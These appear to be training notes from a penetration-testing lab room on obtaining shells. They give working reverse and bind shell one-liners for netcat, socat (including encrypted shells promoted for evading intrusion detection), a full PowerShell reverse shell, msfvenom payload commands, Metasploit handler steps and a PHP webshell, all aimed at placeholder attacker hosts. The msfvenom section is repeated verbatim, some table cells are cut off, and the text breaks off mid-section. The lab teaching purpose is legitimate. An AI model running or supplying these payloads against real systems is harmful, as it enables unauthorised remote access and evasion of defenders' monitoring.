# **1. Introduction to Shells**

---

## **🖥️ What is a Shell?**

A **shell** is a command-line interface (CLI) that allows users to interact with an operating system. It processes commands entered by a user or script and returns the system’s response.

### **🔹 Common Shells:**

|OS|Shell Type|
|---|---|
|**Linux**|`bash`, `sh`, `zsh`, `fish`|
|**Windows**|`cmd.exe`, `PowerShell`|

When targeting remote systems, **we aim to obtain shell access** on the victim machine. This can be achieved through different techniques, such as:

- **Reverse Shells**: The target machine connects **back** to us.
- **Bind Shells**: The target machine **listens** for our connection.

---

## **🎯 Goal of this Room**

- Understand **how shells work** in penetration testing.
- Learn how to **gain command-line access** to remote systems.
- Practice **sending and receiving shells** using real-world scenarios.

### **🛠️ Structure of this Room**

- **Information-based lessons** with examples (`code snippets` and screenshots).
- **Two virtual machines (VMs)**: One Linux, one Windows, for practice.
- **Practice questions** to test your understanding.

Let’s begin by diving into **reverse and bind shells** in the next section! 🚀

---
# **2. Tools for Sending and Receiving Shells**

---

To effectively gain and interact with reverse and bind shells, we need **two main components**:

1. **Malicious shellcode** (the payload) to execute commands on the target.
2. **A listener** to receive the connection and interact with the shell.

## **🔧 Essential Tools for Shells**

---

### **1️⃣ Netcat (nc)**

🛠️ **The Swiss Army Knife of networking.**  
Netcat (`nc`) is a powerful command-line tool used for:

- **Banner grabbing**
- **Port scanning**
- **Reverse shells** (attacker receives a connection)
- **Bind shells** (attacker connects to the victim)

🔹 **Advantages:** ✔️ Pre-installed on most Linux distributions.  
✔️ Simple to use.

🔹 **Disadvantages:** ❌ **Unstable** shells by default.  
❌ Limited **encryption** support.

---

### **2️⃣ Socat**

🛠️ **Netcat on steroids!**  
Socat (`socat`) expands on Netcat, offering:

- **More stable shells**
- **Support for encrypted connections**
- **Advanced networking capabilities**

🔹 **Advantages:** ✔️ More reliable than Netcat.  
✔️ Supports **encrypted** and **IPv6** shells.

🔹 **Disadvantages:** ❌ More **complex syntax** than Netcat.  
❌ Not installed by default on most Linux systems.

**💡 Both Netcat and Socat have `.exe` versions for Windows!**

---

### **3️⃣ Metasploit - multi/handler**

🛠️ **The Metasploit Framework (MSF)**  
The `multi/handler` module in **Metasploit** is:

- Used for catching **reverse shells**.
- Can **upgrade unstable shells** into fully interactive sessions.
- Essential for **staged payloads** and **Meterpreter shells**.

🔹 **Advantages:** ✔️ Fully-featured with many post-exploitation tools.  
✔️ Can **upgrade unstable shells**.  
✔️ Handles **staged payloads** easily.

🔹 **Disadvantages:** ❌ **Heavier** than Netcat/Socat.  
❌ Requires **Metasploit installed**.

---

### **4️⃣ Msfvenom**

🛠️ **Payload Generator for Metasploit**  
`msfvenom` is a **standalone tool** used to create custom payloads for:

- **Reverse shells**
- **Bind shells**
- **Custom exploits**

🔹 **Advantages:** ✔️ Generates payloads **on the fly**.  
✔️ Supports **multiple formats** (`.exe`, `.elf`, `.php`, `.py`).

🔹 **Disadvantages:** ❌ Requires **manual encoding** to bypass AV.

---

### **5️⃣ Online Shell Repositories**

- **[PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)**  
    A **comprehensive** collection of shell payloads.
- **[PentestMonkey Reverse Shell Cheatsheet](http://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)**  
    A quick reference for **reverse shell one-liners**.
- **Kali Linux Web Shells (`/usr/share/webshells`)**  
    Pre-installed **web shells** for PHP, ASP, JSP, etc.
- **[SecLists](https://github.com/danielmiessler/SecLists)**  
    Primarily for **wordlists**, but contains **useful shell scripts**.

---

## **🛠️ Summary Table**

|**Tool**|**Purpose**|**Pros**|**Cons**|
|---|---|---|---|
|**Netcat (nc)**|Basic networking & shells|Simple, pre-installed|Unstable, no encryption|
|**Socat**|Advanced shell handling|More stable, supports encryption|Complex syntax, not default on Linux|
|**Metasploit multi/handler**|Catching reverse shells|Interactive & upgradable|Requires Metasploit|
|**Msfvenom**|Generating payloads|Highly customizable|Can trigger AV detections|
|**Online Repositories**|Ready-made shell payloads|Huge variety of shells|Manual setup required|

🔹 Next, we will **explore how to use these tools** to gain shell access! 🚀

---
# **3. Reverse and Bind Shells**

---

## **🛠️ Understanding Shell Types**

When attacking a remote target, we typically aim to obtain one of two shell types:

1. **Reverse Shells** – The target connects **back to us**.
2. **Bind Shells** – The target **opens a port**, and we connect to it.

Each has advantages and disadvantages, depending on network restrictions.

---

## **1️⃣ Reverse Shells**

💡 **The target machine executes code that connects back to the attacker's system.**

This is the most common type of shell, especially in **CTFs** and real-world pentests.  
It is useful because: ✔️ **Bypasses many firewalls** – outbound connections are often allowed.  
✔️ **Easy to debug** – we control the listener.

However:  
❌ If the attacker is behind **NAT** (e.g., on a home network), they may need to configure **port forwarding** to receive the connection.

### **🖥️ Example - Reverse Shell with Netcat**

**Attacker's machine (listening for the connection):**

```bash
sudo nc -lvnp 443
```

- `-l` → Listen for connections.
- `-v` → Verbose output.
- `-n` → Do not resolve DNS.
- `-p 443` → Listen on port 443.

**Target machine (sending the shell back to the attacker):**

```bash
nc <LOCAL-IP> <PORT> -e /bin/bash
```

- `<LOCAL-IP>` → The attacker's IP.
- `<PORT>` → The attacker's listening port.
- `-e /bin/bash` → Execute `/bin/bash` when connected.

💡 **When the command runs, the attacker gains shell access!** The `whoami` command will confirm execution as the target user.

---

## **2️⃣ Bind Shells**

💡 **The target machine starts a listener, and the attacker connects to it.**

Unlike a reverse shell, a bind shell requires the target to open a **port** that the attacker can connect to.

✔️ **No configuration needed on the attacker's network.**  
✔️ **Can be useful when outbound connections are blocked.**

However:  
❌ **Firewalls may block inbound connections.**  
❌ **Not practical in most modern networks** (due to NAT and firewall rules).

### **🖥️ Example - Bind Shell with Netcat**

**Target machine (listening for an incoming connection):**

```bash
nc -lvnp <port> -e "cmd.exe"
```

- This opens **cmd.exe** on a Windows system.

**Attacker's machine (connecting to the target):**

```bash
nc MACHINE_IP <port>
```

- `MACHINE_IP` → The IP of the target machine.

💡 **If successful, the attacker gets command-line access!**

---

## **3️⃣ Interactive vs. Non-Interactive Shells**

🔹 **Interactive Shells** allow running programs that require user input.  
🔹 **Non-Interactive Shells** **do not** support interactive programs, limiting exploitation.

Example:

```bash
whoami  # ✅ Works in both interactive and non-interactive shells.
ssh user@target  # ❌ Does not work in non-interactive shells.
```

---

## **📝 Summary Table**

|**Shell Type**|**How it Works**|**Pros**|**Cons**|
|---|---|---|---|
|**Reverse Shell**|Target connects back to attacker|✅ Bypasses most firewalls ✅ Easier to debug|❌ Requires attacker to allow inbound connections|
|**Bind Shell**|Target opens a listener|✅ No changes needed on attacker|❌ Likely blocked by firewall|

🔹 **Next, we will explore ways to improve shell stability!** 🚀

---
# **4. Netcat for Reverse and Bind Shells**

---

## **🛠️ Using Netcat for Shells**

Netcat (`nc`) is a simple but powerful networking tool that can create both **reverse** and **bind** shells. Below, we'll cover how to: ✔️ **Start a listener for a reverse shell.**  
✔️ **Connect to a bind shell.**

---

## **1️⃣ Reverse Shell with Netcat**

💡 **The target machine executes shellcode to connect back to the attacker's machine.**  
To receive a reverse shell, we must first set up a **listener** on our attacking machine.

### **🖥️ Setting Up a Netcat Listener**

```bash
nc -lvnp <port-number>
```

- `-l` → Start a **listener**.
- `-v` → Verbose output (optional).
- `-n` → Prevent hostname resolution.
- `-p <port>` → Specify the port number.

### **🖥️ Example (Listening on Port 443)**

```bash
sudo nc -lvnp 443
```

🔹 **Why port 443?**  
Many firewalls **allow outbound connections** to well-known ports like **80 (HTTP), 443 (HTTPS), and 53 (DNS)**.  
If outbound connections are **restricted**, using a common port increases the chance of success.

### **🖥️ Target Machine (Executing Reverse Shell)**

```bash
nc <ATTACKER-IP> 443 -e /bin/bash
```

- `<ATTACKER-IP>` → Your machine's IP.
- `-e /bin/bash` → Execute **Bash shell** on the connection.

📌 **Once the target executes the command, you'll gain access to a shell on the target machine!**

---

## **2️⃣ Connecting to a Bind Shell with Netcat**

💡 **The target machine already has a listener running, waiting for the attacker to connect.**  
If we know a **bind shell is running**, we can connect to it.

### **🖥️ Attacker Connecting to a Bind Shell**

```bash
nc <TARGET-IP> <PORT>
```

- `<TARGET-IP>` → The IP of the compromised machine.
- `<PORT>` → The port number the shell is listening on.

### **🖥️ Example (Target Listening on Port 4444)**

**Attacker connects:**

```bash
nc <TARGET-IP> 4444
```

If successful, the attacker now has **command-line access** on the target system!

---

## **📝 Summary Table**

|**Shell Type**|**Attacker's Action**|**Target's Action**|
|---|---|---|
|**Reverse Shell**|Set up a listener|Connect back to attacker (`nc <ATTACKER-IP> <PORT> -e /bin/bash`)|
|**Bind Shell**|Connect to target (`nc <TARGET-IP> <PORT>`)|Open a listener (`nc -lvnp <PORT> -e /bin/bash`)|

🔹 **Next, we'll explore improving shell stability!** 🚀

---
# **6. Using Socat for Shells**

---

## **🛠️ What is Socat?**

Socat is like **Netcat on steroids**. It creates **a connection between two points**, such as: ✔️ A **listening port** and **your keyboard**  
✔️ A **listening port** and **a file**  
✔️ **Two listening ports**

---

## **1️⃣ Reverse Shells with Socat**

Reverse shells require a **listener** on the attacker machine and a connection from the target.

### **🖥️ Listener on Attacker (Linux)**

```bash
socat TCP-L:<port> -
```

✔️ `TCP-L:<port>` → Opens a listening port  
✔️ `-` → Connects the shell to your terminal

### **🖥️ Send Reverse Shell (Windows Target)**

```powershell
socat TCP:<LOCAL-IP>:<LOCAL-PORT> EXEC:powershell.exe,pipes
```

✔️ `pipes` → Ensures smooth execution of PowerShell

### **🖥️ Send Reverse Shell (Linux Target)**

```bash
socat TCP:<LOCAL-IP>:<LOCAL-PORT> EXEC:"bash -li"
```

---

## **2️⃣ Bind Shells with Socat**

Bind shells require a **listener on the target**, and the attacker connects to it.

### **🖥️ Start Bind Shell (Linux Target)**

```bash
socat TCP-L:<PORT> EXEC:"bash -li"
```

### **🖥️ Start Bind Shell (Windows Target)**

```powershell
socat TCP-L:<PORT> EXEC:powershell.exe,pipes
```

### **🖥️ Connect to Bind Shell (Attacker)**

```bash
socat TCP:<TARGET-IP>:<TARGET-PORT> -
```

---

## **3️⃣ Fully Stable Linux TTY Reverse Shell**

This method gives **full interactivity**, including: ✔️ **Arrow keys, Ctrl + C, and tab completion**  
✔️ **Using `nano` or `vim`**  
✔️ **Running SSH inside the shell**

### **🖥️ Listener on Attacker (Fully Stable)**

```bash
socat TCP-L:<port> FILE:`tty`,raw,echo=0
```

✔️ `FILE:\`tty``→ Connects the shell to the terminal ✔️`raw,echo=0` → Stabilizes input

### **🖥️ Send Shell from Target (Linux Only)**

```bash
socat TCP:<attacker-ip>:<attacker-port> EXEC:"bash -li",pty,stderr,sigint,setsid,sane
```

✔️ `pty` → Allocates a pseudo-terminal  
✔️ `stderr` → Ensures error messages are visible  
✔️ `sigint` → Allows **Ctrl + C** inside the shell  
✔️ `setsid` → Runs shell as a new session  
✔️ `sane` → Restores normal shell behavior

---

## **📌 Troubleshooting: Enable Verbose Mode**

If **socat** isn't working, **increase verbosity**:

```bash
socat -d -d TCP:<attacker-ip>:<attacker-port> EXEC:"bash -li",pty,stderr,sigint,setsid,sane
```

✔️ `-d -d` → Enables debug mode

---

## **📝 Summary Table**

|**Shell Type**|**Attacker (Listener)**|**Target (Payload)**|
|---|---|---|
|**Reverse Shell (Linux)**|`socat TCP-L:<port> -`|`socat TCP:<attacker-ip>:<attacker-port> EXEC:"bash -li"`|
|**Reverse Shell (Windows)**|`socat TCP-L:<port> -`|`socat TCP:<attacker-ip>:<attacker-port> EXEC:powershell.exe,pipes`|
|**Bind Shell (Linux)**|`socat TCP:<target-ip>:<target-port> -`|`socat TCP-L:<port> EXEC:"bash -li"`|
|**Bind Shell (Windows)**|`socat TCP:<target-ip>:<target-port> -`|`socat TCP-L:|

---
# **7. Creating Encrypted Shells with Socat**

---

## **🔐 Why Use Encrypted Shells?**

✔️ **Prevents eavesdropping** – Encrypted shells **cannot be spied on** unless you have the decryption key.  
✔️ **Bypasses IDS/IPS** – Many **Intrusion Detection Systems (IDS)** look for plaintext shells but may ignore encrypted traffic.  
✔️ **Secure communication** – Reduces the risk of MITM (Man-In-The-Middle) attacks.

---

## **1️⃣ Generating a Certificate**

Before we can create an **encrypted** shell, we need to generate a **self-signed certificate**.

### **🔹 Step 1: Generate the SSL Key & Certificate**

Run this on **your attacking machine**:

```bash
openssl req --newkey rsa:2048 -nodes -keyout shell.key -x509 -days 362 -out shell.crt
```

✔️ `rsa:2048` → Creates a **2048-bit RSA key**  
✔️ `-nodes` → Doesn't encrypt the private key  
✔️ `-x509 -days 362` → Self-signs the certificate for **362 days**

---

### **🔹 Step 2: Merge Key & Certificate**

```bash
cat shell.key shell.crt > shell.pem
```

✔️ Creates a **combined certificate file** (`.pem`) that Socat will use.

---

## **2️⃣ Reverse Shell with Encryption**

A **Reverse Shell** means the **target connects back to the attacker**.

### **🖥️ Start Encrypted Listener (Attacker)**

```bash
socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 -
```

✔️ `OPENSSL-LISTEN:<PORT>` → Starts an **encrypted** listener  
✔️ `cert=shell.pem` → Uses the **generated certificate**  
✔️ `verify=0` → Disables verification (since we’re using a **self-signed** cert)

---

### **🖥️ Send Encrypted Reverse Shell (Target)**

```bash
socat OPENSSL:<ATTACKER-IP>:<PORT>,verify=0 EXEC:/bin/bash
```

✔️ **Executes Bash shell** while encrypting communication.

---

## **3️⃣ Bind Shell with Encryption**

A **Bind Shell** means the **target opens a listener**, and the attacker connects to it.

### **🖥️ Start Encrypted Bind Shell (Target)**

```bash
socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 EXEC:/bin/bash
```

### **🖥️ Connect to Encrypted Bind Shell (Attacker)**

```bash
socat OPENSSL:<TARGET-IP>:<PORT>,verify=0 -
```

---

## **4️⃣ Windows Encrypted Shell**

🔹 Works the same way as **Linux**, but **replaces Bash with PowerShell (cmd.exe also works).**

### **🖥️ Start Encrypted Bind Shell (Windows Target)**

```powershell
socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 EXEC:powershell.exe,pipes
```

### **🖥️ Connect to Windows Bind Shell (Attacker)**

```bash
socat OPENSSL:<TARGET-IP>:<PORT>,verify=0 -
```

---

## **5️⃣ Fully Stable TTY Reverse Shell with Encryption**

If the target is **Linux**, we can combine **encryption with full interactivity**.

### **🖥️ Start Secure Fully Interactive Listener**

```bash
socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 FILE:`tty`,raw,echo=0
```

### **🖥️ Send Encrypted Fully Interactive Shell**

```bash
socat OPENSSL:<ATTACKER-IP>:<PORT>,verify=0 EXEC:"bash -li",pty,stderr,sigint,setsid,sane
```

---

## **📌 Summary Table**

|**Shell Type**|**Attacker (Listener)**|**Target (Payload)**|
|---|---|---|
|**Encrypted Reverse Shell (Linux)**|`socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 -`|`socat OPENSSL:<ATTACKER-IP>:<PORT>,verify=0 EXEC:/bin/bash`|
|**Encrypted Reverse Shell (Windows)**|`socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 -`|`socat OPENSSL:<ATTACKER-IP>:<PORT>,verify=0 EXEC:powershell.exe,pipes`|
|**Encrypted Bind Shell (Linux)**|`socat OPENSSL:<TARGET-IP>:<PORT>,verify=0 -`|`socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 EXEC:/bin/bash`|
|**Encrypted Bind Shell (Windows)**|`socat OPENSSL:<TARGET-IP>:<PORT>,verify=0 -`|`socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 EXEC:powershell.exe,pipes`|
|**Fully Stable Encrypted TTY (Linux)**|`socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 FILE:\`tty`,raw,echo=0`|`socat OPENSSL:<ATTACKER-IP>:<PORT>,verify=0 EXEC:"bash -li",pty,stderr,sigint,setsid,sane`|

---

## **🎯 Key Takeaways**

✔️ **Encrypting shells hides traffic from IDS**  
✔️ **Self-signed certs must be used on the listener**  
✔️ **Stable interactive TTYs are possible with Socat & OpenSSL**

---

🔹 **Next, we'll explore using Metasploit to generate and handle shells!** 🚀

---
# **8. Common Reverse & Bind Shell Payloads**

---

## **🛠 Overview**

Before diving into **msfvenom**, let's explore some of the most **common payloads** used with the tools we've already covered. These include **Netcat, Bash, and PowerShell shells**.

---

## **1️⃣ Netcat Bind Shell**

### **🔹 Bind Shell using Netcat (with -e)**

⚠️ **Warning:** The `-e` option is **not available** in modern Netcat versions due to security concerns.

```bash
nc -lvnp <PORT> -e /bin/bash
```

✔️ Opens a **listener** on `<PORT>`  
✔️ Executes `/bin/bash` when a **connection is established**

#### **🎯 Attacker connects to the bind shell:**

```bash
nc <TARGET-IP> <PORT>
```

---

## **2️⃣ Netcat Reverse Shell**

### **🔹 Reverse Shell using Netcat (with -e)**

⚠️ **Warning:** This method is **insecure** and **deprecated in many Netcat versions**.

```bash
nc <ATTACKER-IP> <PORT> -e /bin/bash
```

✔️ Target **connects back** to the attacker's machine.

#### **🎯 Attacker starts a listener:**

```bash
nc -lvnp <PORT>
```

---

## **3️⃣ Netcat Reverse Shell (without -e)**

If `-e` is **not available**, use **FIFO pipes**:

```bash
mkfifo /tmp/f; nc <ATTACKER-IP> <PORT> < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f
```

✔️ Uses **FIFO pipes** instead of `-e`  
✔️ **Sends shell output** through named pipe (`/tmp/f`)

#### **🎯 Attacker starts a listener:**

```bash
nc -lvnp <PORT>
```

---

## **4️⃣ Netcat Bind Shell (without -e)**

If `-e` is unavailable for a **bind shell**, use:

```bash
mkfifo /tmp/f; nc -lvnp <PORT> < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f
```

✔️ Creates **bind shell** using FIFO pipes.

#### **🎯 Attacker connects to the bind shell:**

```bash
nc <TARGET-IP> <PORT>
```

---

## **5️⃣ Windows PowerShell Reverse Shell**

### **🔹 Reverse Shell using PowerShell**

```powershell
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('<ATTACKER-IP>',<PORT>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

✔️ Executes **PowerShell commands remotely**.  
✔️ Works on **Windows Server**.

#### **🎯 Attacker starts a listener:**

```bash
nc -lvnp <PORT>
```

---

## **6️⃣ Useful Resources**

🛠 **PayloadsAllTheThings** – Repository of common **one-liner shell payloads**:  
🔗 [https://github.com/swisskyrepo/PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

## **📌 Summary Table**

|**Shell Type**|**Target (Payload)**|**Attacker (Listener)**|
|---|---|---|
|**Netcat Reverse Shell (with -e)**|`nc <ATTACKER-IP> <PORT> -e /bin/bash`|`nc -lvnp <PORT>`|
|**Netcat Reverse Shell (without -e)**|`mkfifo /tmp/f; nc < /tmp/f|/bin/sh >/tmp/f 2>&1; rm /tmp/f`|
|**Netcat Bind Shell (with -e)**|`nc -lvnp <PORT> -e /bin/bash`|`nc <TARGET-IP> <PORT>`|
|**Netcat Bind Shell (without -e)**|`mkfifo /tmp/f; nc -lvnp < /tmp/f|/bin/sh >/tmp/f 2>&1; rm /tmp/f`|
|**PowerShell Reverse Shell (Windows)**|`powershell -c "$client = New-Object System.Net.Sockets.TCPClient('<ATTACKER-IP>',<PORT>);...`|`nc -lvnp <PORT>`|

---

## **🎯 Key Takeaways**

✔️ **Netcat** is a simple but powerful **networking tool** for shells.  
✔️ **FIFO pipes** can be used when `-e` is **not available**.  
✔️ **PowerShell** is commonly used for **Windows reverse shells**.

---

🚀 **Next, we’ll cover msfvenom for generating payloads!**

---
# **9. Msfvenom: Payload Generation**

---

## **🛠 Overview**

**Msfvenom** is a **payload generator** used for creating **reverse and bind shells** in various formats (e.g., `.exe`, `.aspx`, `.war`, `.py`). It is part of **Metasploit** and is also used for **buffer overflow exploits** and **custom shellcode generation**.

---

## **1️⃣ Msfvenom Syntax**

```bash
msfvenom -p <PAYLOAD> <OPTIONS>
```

✔️ `-p` → Specifies the **payload type**  
✔️ `-f` → Defines the **output format**  
✔️ `-o` → Specifies the **output filename**  
✔️ `LHOST` → Defines the **attacker's IP**  
✔️ `LPORT` → Defines the **listener port**

### **🔹 Example: Windows x64 Reverse Shell**

```bash
msfvenom -p windows/x64/shell/reverse_tcp -f exe -o shell.exe LHOST=<ATTACKER-IP> LPORT=<PORT>
```

✔️ Generates a **Windows EXE payload** for a reverse shell.

---

## **2️⃣ Staged vs. Stageless Payloads**

|**Type**|**Description**|**Naming**|
|---|---|---|
|**Staged Payloads**|**Sent in two parts:** small **stager** executes first, then downloads full payload.|`windows/meterpreter/reverse_tcp`|
|**Stageless Payloads**|**Standalone shellcode** that sends a shell back immediately.|`windows/meterpreter_reverse_tcp`|

### **🔹 Example**

#### **📌 Staged Reverse Shell**

```bash
msfvenom -p windows/meterpreter/reverse_tcp -f exe -o shell.exe LHOST=<ATTACKER-IP> LPORT=<PORT>
```

✔️ Requires **Metasploit's multi/handler** to catch the shell.

#### **📌 Stageless Reverse Shell**

```bash
msfvenom -p windows/meterpreter_reverse_tcp -f exe -o shell.exe LHOST=<ATTACKER-IP> LPORT=<PORT>
```

✔️ **Self-contained** payload.

---

## **3️⃣ Payload Naming Conventions**

The **payload naming convention** follows this pattern:

```bash
<OS>/<arch>/<payload>
```

|**Example Payload**|**Description**|
|---|---|
|`linux/x86/shell_reverse_tcp`|Stageless **Linux x86** reverse shell|
|`windows/x64/meterpreter/reverse_tcp`|Staged **Windows x64** Meterpreter shell|
|`windows/shell_reverse_tcp`|Stageless **Windows 32-bit** shell|

---

## **4️⃣ Finding Available Payloads**

To **list all available payloads**:

```bash
msfvenom --list payloads
```

✔️ To **filter for a specific target**:

```bash
msfvenom --list payloads | grep windows
```

---

## **5️⃣ Example: Linux Reverse Shell**

```bash
msfvenom -p linux/x86/shell_reverse_tcp -f elf -o shell.elf LHOST=<ATTACKER-IP> LPORT=<PORT>
```

✔️ Generates a **Linux ELF binary**.

---

## **6️⃣ Example: Web-based Payloads**

### **🔹 ASPX Web Shell**

```bash
msfvenom -p windows/meterpreter/reverse_tcp -f aspx -o shell.aspx LHOST=<ATTACKER-IP> LPORT=<PORT>
```

✔️ Upload this **ASPX shell** to a **Windows IIS web server**.

---

## **📌 Summary Table**

|**OS**|**Payload**|**Format**|**Command**|
|---|---|---|---|
|**Windows (EXE)**|`windows/meterpreter/reverse_tcp`|EXE|`-f exe -o shell.exe`|
|**Linux (ELF)**|`linux/x86/meterpreter_reverse_tcp`|ELF|`-f elf -o shell.elf`|
|**Web Shell (ASPX)**|`windows/meterpreter/reverse_tcp`|ASPX|`-f aspx -o shell.aspx`|

---

## **🎯 Key Takeaways**

✔️ **Stageless payloads** are **easier** to use but **easier to detect**.  
✔️ **Staged payloads** require **Metasploit's multi/handler**.  
✔️ **Msfvenom supports multiple output formats** for different environments.

---

🚀 **Next, we’ll set up a Metasploit listener to catch the shell!**

---

# **9. Msfvenom: Payload Generation**

---

## **🛠 Overview**

**Msfvenom** is a **payload generator** used for creating **reverse and bind shells** in various formats (e.g., `.exe`, `.aspx`, `.war`, `.py`). It is part of **Metasploit** and is also used for **buffer overflow exploits** and **custom shellcode generation**.

---

## **1️⃣ Msfvenom Syntax**

```bash
msfvenom -p <PAYLOAD> <OPTIONS>
```

✔️ `-p` → Specifies the **payload type**  
✔️ `-f` → Defines the **output format**  
✔️ `-o` → Specifies the **output filename**  
✔️ `LHOST` → Defines the **attacker's IP**  
✔️ `LPORT` → Defines the **listener port**

### **🔹 Example: Windows x64 Reverse Shell**

```bash
msfvenom -p windows/x64/shell/reverse_tcp -f exe -o shell.exe LHOST=<ATTACKER-IP> LPORT=<PORT>
```

✔️ Generates a **Windows EXE payload** for a reverse shell.

---

## **2️⃣ Staged vs. Stageless Payloads**

|**Type**|**Description**|**Naming**|
|---|---|---|
|**Staged Payloads**|**Sent in two parts:** small **stager** executes first, then downloads full payload.|`windows/meterpreter/reverse_tcp`|
|**Stageless Payloads**|**Standalone shellcode** that sends a shell back immediately.|`windows/meterpreter_reverse_tcp`|

### **🔹 Example**

#### **📌 Staged Reverse Shell**

```bash
msfvenom -p windows/meterpreter/reverse_tcp -f exe -o shell.exe LHOST=<ATTACKER-IP> LPORT=<PORT>
```

✔️ Requires **Metasploit's multi/handler** to catch the shell.

#### **📌 Stageless Reverse Shell**

```bash
msfvenom -p windows/meterpreter_reverse_tcp -f exe -o shell.exe LHOST=<ATTACKER-IP> LPORT=<PORT>
```

✔️ **Self-contained** payload.

---

## **3️⃣ Payload Naming Conventions**

The **payload naming convention** follows this pattern:

```bash
<OS>/<arch>/<payload>
```

|**Example Payload**|**Description**|
|---|---|
|`linux/x86/shell_reverse_tcp`|Stageless **Linux x86** reverse shell|
|`windows/x64/meterpreter/reverse_tcp`|Staged **Windows x64** Meterpreter shell|
|`windows/shell_reverse_tcp`|Stageless **Windows 32-bit** shell|

---

## **4️⃣ Finding Available Payloads**

To **list all available payloads**:

```bash
msfvenom --list payloads
```

✔️ To **filter for a specific target**:

```bash
msfvenom --list payloads | grep windows
```

---

## **5️⃣ Example: Linux Reverse Shell**

```bash
msfvenom -p linux/x86/shell_reverse_tcp -f elf -o shell.elf LHOST=<ATTACKER-IP> LPORT=<PORT>
```

✔️ Generates a **Linux ELF binary**.

---

## **6️⃣ Example: Web-based Payloads**

### **🔹 ASPX Web Shell**

```bash
msfvenom -p windows/meterpreter/reverse_tcp -f aspx -o shell.aspx LHOST=<ATTACKER-IP> LPORT=<PORT>
```

✔️ Upload this **ASPX shell** to a **Windows IIS web server**.

---

## **📌 Summary Table**

|**OS**|**Payload**|**Format**|**Command**|
|---|---|---|---|
|**Windows (EXE)**|`windows/meterpreter/reverse_tcp`|EXE|`-f exe -o shell.exe`|
|**Linux (ELF)**|`linux/x86/meterpreter_reverse_tcp`|ELF|`-f elf -o shell.elf`|
|**Web Shell (ASPX)**|`windows/meterpreter/reverse_tcp`|ASPX|`-f aspx -o shell.aspx`|

---

## **🎯 Key Takeaways**

✔️ **Stageless payloads** are **easier** to use but **easier to detect**.  
✔️ **Staged payloads** require **Metasploit's multi/handler**.  
✔️ **Msfvenom supports multiple output formats** for different environments.

---

🚀 **Next, we’ll set up a Metasploit listener to catch the shell!**

---
# **10. Metasploit Multi/Handler**

---

## **🛠 Overview**

**Multi/Handler** is a **Metasploit module** used to **catch reverse shells**, making it **essential for staged payloads** (e.g., Meterpreter shells).

✔️ **Works with reverse shells**  
✔️ **Required for Meterpreter sessions**  
✔️ **Useful for handling multiple sessions**

---

## **1️⃣ Launching Multi/Handler**

### **🔹 Step 1: Open Metasploit**

```bash
msfconsole
```

### **🔹 Step 2: Use Multi/Handler**

```bash
use exploit/multi/handler
```

---

## **2️⃣ Configuring Multi/Handler**

Use the `options` command to **view available settings**:

```bash
options
```

✔️ **Three essential parameters**:

- `PAYLOAD` → Defines the **payload type**
- `LHOST` → Sets the **attacker's IP**
- `LPORT` → Defines the **listener port**

### **🔹 Setting Parameters**

```bash
set PAYLOAD <payload>
set LHOST <ATTACKER-IP>
set LPORT <PORT>
```

✔️ **Example for a staged Meterpreter shell**:

```bash
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.10.10.10
set LPORT 4444
```

---

## **3️⃣ Starting the Listener**

### **🔹 Run as a Background Job**

```bash
exploit -j
```

✔️ `-j` runs the handler as a **background job**  
✔️ Allows **handling multiple shells** simultaneously

---

## **4️⃣ Handling Reverse Shells**

When the **target executes the payload**, the **handler receives the connection**:

```bash
[*] Sending stage (180291 bytes) to 10.10.10.50
[*] Meterpreter session 1 opened (10.10.10.10:4444 -> 10.10.10.50:51321)
```

### **🔹 Interacting with Sessions**

✔️ **List all active sessions**:

```bash
sessions
```

✔️ **Interact with a specific session**:

```bash
sessions -i <SESSION-ID>
```

✔️ **Example**:

```bash
sessions -i 1
```

✔️ **Background a session**:

```bash
CTRL + Z
```

✔️ **Re-foreground a session**:

```bash
sessions -i 1
```

---

## **5️⃣ Running Multi/Handler with Privileges**

✔️ **Listening on ports below 1024 requires root**:

```bash
sudo msfconsole
use exploit/multi/handler
```

---

## **📌 Summary Table**

|**Command**|**Description**|
|---|---|
|`use exploit/multi/handler`|Load Multi/Handler|
|`set PAYLOAD windows/meterpreter/reverse_tcp`|Define payload|
|`set LHOST <IP>`|Set attacker's IP|
|`set LPORT <PORT>`|Set listening port|
|`exploit -j`|Start listener in background|
|`sessions`|List active sessions|
|`sessions -i <ID>`|Interact with a session|

---

## **🎯 Key Takeaways**

✔️ **Multi/Handler is essential** for catching **reverse shells & Meterpreter sessions**.  
✔️ **Run the listener as a background job** for handling multiple sessions.  
✔️ **Use `sessions -i` to interact with compromised machines**.

---

🚀 **Next, we’ll use Metasploit for post-exploitation techniques!**

---
# **11. Webshells and Remote Code Execution (RCE)**

---

## **🛠 Overview**

A **webshell** is a **script** (PHP, ASP, etc.) that allows **command execution** on a target web server. Webshells are useful for:  
✔️ **Gaining remote access** via a web interface  
✔️ **Bypassing firewalls** and restrictions  
✔️ **Escalating from RCE to a full reverse shell**

---

## **1️⃣ Basic PHP Webshell**

The simplest **one-liner** PHP webshell:

```php
<?php echo "<pre>" . shell_exec($_GET["cmd"]) . "</pre>"; ?>
```

### **🔹 How It Works**

✔️ **Receives input via a GET parameter (`cmd`)**  
✔️ **Executes the input using `shell_exec()`**  
